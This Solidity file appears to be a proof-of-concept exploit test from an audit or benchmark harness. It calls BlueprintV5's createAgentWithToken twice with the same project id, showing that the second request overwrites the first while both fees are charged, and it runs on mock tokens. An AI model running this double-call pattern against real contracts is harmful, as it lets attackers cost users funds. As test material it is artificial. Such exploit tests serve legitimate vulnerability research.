// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract AtomicCaller_205_L12_r1 {
    BlueprintV5 public bp;
    MockERC20 public token;

    constructor(BlueprintV5 _bp, MockERC20 _token) {
        bp = _bp;
        token = _token;
    }

    function approve(address spender, uint256 amount) external {
        token.approve(spender, amount);
    }

    function doubleCall(bytes32 pid, string memory prop, string memory url1, string memory url2, address tok)
        external
        returns (bool firstOk, bool secondOk)
    {
        (firstOk,) = address(bp).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                prop,
                address(0),
                url1,
                tok
            )
        );
        (secondOk,) = address(bp).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                prop,
                address(0),
                url2,
                tok
            )
        );
    }
}

contract Exploit_205_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        AtomicCaller_205_L12_r1 caller = new AtomicCaller_205_L12_r1(blueprint, mockToken);
        mockToken.mint(address(caller), 1000);
        caller.approve(address(blueprint), 1000);

        _attacker(address(caller));
        _protocol(address(blueprint));

        bytes32 pid = keccak256("atomic-project");
        uint256 balBefore = mockToken.balanceOf(address(caller));

        (bool firstOk, bool secondOk) = caller.doubleCall(
            pid, "base64Proposal", "https://server1", "https://server2", address(mockToken)
        );

        uint256 balAfter = mockToken.balanceOf(address(caller));

        assertTrue(firstOk, "first request failed");
        assertTrue(secondOk, "second request did not overwrite - vulnerability absent");
        assertTrue(balBefore - balAfter == 200, "expected two fees paid for two requests");
    }
}
